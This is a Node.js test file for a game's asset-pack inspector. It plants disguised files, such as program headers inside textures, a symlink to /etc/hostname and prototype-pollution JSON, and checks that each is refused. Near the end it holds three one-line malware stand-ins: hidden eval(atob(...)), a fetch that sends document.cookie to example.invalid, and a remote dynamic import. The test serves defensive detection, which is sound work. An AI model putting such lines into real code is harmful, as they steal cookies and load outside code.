import test from 'node:test'
import assert from 'node:assert/strict'
import {createHash} from 'node:crypto'
import {cpSync,linkSync,mkdirSync,mkdtempSync,readFileSync,readdirSync,rmSync,symlinkSync,writeFileSync} from 'node:fs'
import {join} from 'node:path'
import {inspect,jpg,mp3,png,wav,font} from '../pages/inspect.mjs'

const pub='runtime/public/'
const read=name=>readFileSync(pub+name)
const manifest=name=>JSON.parse(read(name))
const map=manifest('map.json')
const named=(b,ext)=>createHash('sha256').update(b).digest('hex').slice(0,20)+'.'+ext
const pack=readdirSync(pub)
const pick=ext=>read(pack.find(n=>n.endsWith('.'+ext)))
// The outline of a Windows program: headers only, with no code in it.
function program(){
  const b=Buffer.alloc(1024)
  b.write('MZ');b.writeUInt32LE(128,60);b.write('PE\0\0',128,'latin1')
  b.writeUInt16LE(0x14c,132);b.writeUInt16LE(1,134);b.writeUInt16LE(224,148)
  return b
}
const zip=Buffer.concat([Buffer.from('504b0304140000000000','hex'),Buffer.alloc(16),Buffer.from([5,0,0,0]),Buffer.from('a.txthello')])
function noise(n){const b=Buffer.alloc(n);let x=1;for(let i=0;i<n;i++){x=Math.imul(x,48271)%2147483647;b[i]=x>>8};return b}

// A copy of the pack made of hard links. Every edit deletes the link first, so the checkout is never written to.
function copy(t){
  mkdirSync('dist',{recursive:true})
  const root=mkdtempSync('dist/inspect-')
  t.after(()=>rmSync(root,{recursive:true,force:true}))
  mkdirSync(join(root,pub),{recursive:true})
  for(const n of pack)linkSync(pub+n,join(root,pub+n))
  for(const n of ['hitboxes','nav','wood'])linkSync('runtime/'+n+'.json',join(root,'runtime/'+n+'.json'))
  cpSync('mods',join(root,'mods'),{recursive:true})
  const put=(name,b)=>{rmSync(join(root,name),{force:true});writeFileSync(join(root,name),b)}
  return {root,put}
}

test('the game pack passes',async()=>{
  const {files,problems}=await inspect()
  assert.deepEqual(problems,[])
  assert.equal(files,pack.length)
})
test('pictures, sounds and fonts are read to the last byte',()=>{
  const track=pick('mp3')
  for(const [parse,b] of [[jpg,pick('jpg')],[png,pick('png')],[wav,pick('wav')],[mp3,track],[font,pick('ttf')]]){
    parse(b)
    assert.throws(()=>parse(Buffer.concat([b,noise(5000)])),undefined,parse.name+' with extra data')
    assert.throws(()=>parse(b.subarray(0,20)),undefined,parse.name+' cut short')
    assert.throws(()=>parse(program()),undefined,parse.name+' is a program')
    assert.throws(()=>parse(noise(50000)),undefined,parse.name+' is noise')
  }
})
test('disguised submissions are refused',async t=>{
  // One submission holds every trick, each in its own file, so the pack is only read twice.
  const {root,put}=copy(t),expected=[]
  const expect=(label,path,why)=>expected.push({label,path,why})
  const world=manifest('map.json'),guns=Object.values(world.arsenal).map(g=>g.parts[0])
  const model=read(guns[0][1]),picture=read(guns[0][0])
  const swap=(label,slot,b,ext,why)=>{
    const n=named(b,ext);put(pub+n,b);guns.shift()[slot]=n;expect(label,pub+n,why)
  }
  swap('program as a model',1,program(),'bin',/Windows program/)
  swap('program after a model',1,Buffer.concat([model,program()]),'bin',/Windows program/)
  swap('archive after a texture',0,Buffer.concat([picture,zip]),'jpg',/ZIP archive/)
  swap('encrypted data as a model',1,noise(96*200),'bin',/impossible/)
  swap('encrypted data inside a model',1,Buffer.concat([model,noise(96*20)]),'bin',/impossible/)
  swap('script as a model',1,Buffer.from('#!/bin/sh\necho hello\n'),'bin',/shell script/)
  swap('page as a texture',0,Buffer.from('<script>alert(1)</script>'),'jpg',/not a JPEG/)
  swap('program as a texture',0,program(),'jpg',/Windows program/)
  put(pub+'map.json',JSON.stringify(world))
  const loose=pack.find(n=>n.endsWith('.wav'))
  put(pub+loose,Buffer.concat([read(loose),noise(64)]))
  expect('same name, new contents',pub+loose,/name does not match/)
  const stray=named(noise(96),'bin');put(pub+stray,noise(96))
  expect('file nothing uses',pub+stray,/no manifest uses/)
  put(pub+'motion.wasm',Buffer.concat([read('motion.wasm'),Buffer.from([0,2,1,97])]))
  expect('changed compiled code',pub+'motion.wasm',/compiled code/)
  put(pub+'quickjs.wasm',Buffer.from([0,97,115,109,1,0,0,0]))
  expect('other contents under an approved name',pub+'quickjs.wasm',/compiled code/)
  put(pub+'setup.exe',program());expect('installer',pub+'setup.exe',/not allowed/)
  put(pub+'logo.svg','<svg/>');expect('vector image',pub+'logo.svg',/not allowed/)
  put(pub+'spatial.json','{"__proto__":{"a":1}}');expect('reserved name',pub+'spatial.json',/reserved name/)
  put(pub+'radio.json','["https://example.com/x.wav"]');expect('outside link',pub+'radio.json',/link, path or markup/)
  put(pub+'radar.json','["<img src=x>"]');expect('markup',pub+'radar.json',/link, path or markup/)
  put(pub+'patterns.json','["'+'0'.repeat(20)+'.wav"]');expect('missing file',pub+'patterns.json',/missing file/)
  const list=manifest('views.json'),edited=(code,why,b)=>{
    const n=named(b,'bin');put(pub+n,b);list[code].file=n;expect(code,pub+n,why)
  }
  const corner=Buffer.from(read(list.usp.file)),[,at,count]=list.usp.parts[0]
  corner.writeUInt32LE(count,at+count*40)
  edited('usp',/corner that does not exist/,corner)
  edited('deagle',/unexplained bytes/,Buffer.concat([read(list.deagle.file),Buffer.alloc(64)]))
  put(pub+'views.json',JSON.stringify(list))
  put('mods/quickdraw/config.json','{"url":"x"}');expect('bad drill','mods/quickdraw/config.json',/Unknown SDK field/)
  const link=pack.find(n=>n.endsWith('.png'))
  rmSync(join(root,pub+link));symlinkSync('/etc/hostname',join(root,pub+link));expect('link',pub+link,/link or special/)
  put('mods/quickdraw/view.js','export const changed=1')
  // one-line stand-ins for known tricks. None of them works. Split up so this file passes its own check
  put('mods/quickdraw/rules.mjs',"ev"+"al(atob('MSsx'))");expect('hidden code','mods/quickdraw/rules.mjs',/suspected malware/)
  put(pub+'sound.js',"fetch('https://example.invalid/?c='+document"+".cookie)");expect('cookie theft',pub+'sound.js',/suspected malware/)
  put(pub+'touch.js',"await im"+"port('https://example.invalid/mod.js')")
  const {problems,review,signs,approve}=await inspect(root,'.')
  assert.match(signs[pub+'touch.js'],/another site/)
  assert.equal(approve.find(a=>a.path===pub+loose)?.what,'replaced')
  assert.equal(approve.find(a=>a.path===pub+stray)?.what,'new')
  for(const {label,path,why} of expected)
    assert.ok(problems.some(p=>p.path===path&&why.test(p.why)),label+': '+JSON.stringify(problems.filter(p=>p.path===path)))
  assert.deepEqual(problems.filter(p=>!expected.some(e=>e.path===p.path)),[],'only the planted files are refused')
  assert.deepEqual(review.filter(p=>p.startsWith('mods/')),['mods/quickdraw/config.json','mods/quickdraw/rules.mjs','mods/quickdraw/view.js'])
})
test('a copy without the mods folder is inspected all the same',async t=>{
  const {root}=copy(t)
  rmSync(join(root,'mods'),{recursive:true})
  assert.deepEqual((await inspect(root,'.')).problems,[])
})
test('a new, valid model is accepted',async t=>{
  const {root,put}=copy(t)
  const old=map.arsenal.elite.parts[0][1],b=Buffer.from(read(old))
  for(let i=0;i<b.length;i+=32)b.writeFloatLE(b.readFloatLE(i)*1.01,i)
  const n=named(b,'bin');put(pub+n,b)
  // the packed copy keeps the old model, so only the loose reference moves
  const m=manifest('map.json');m.arsenal.elite.parts[0][1]=n
  put(pub+'map.json',JSON.stringify(m))
  assert.deepEqual((await inspect(root,'.')).problems,[])
})
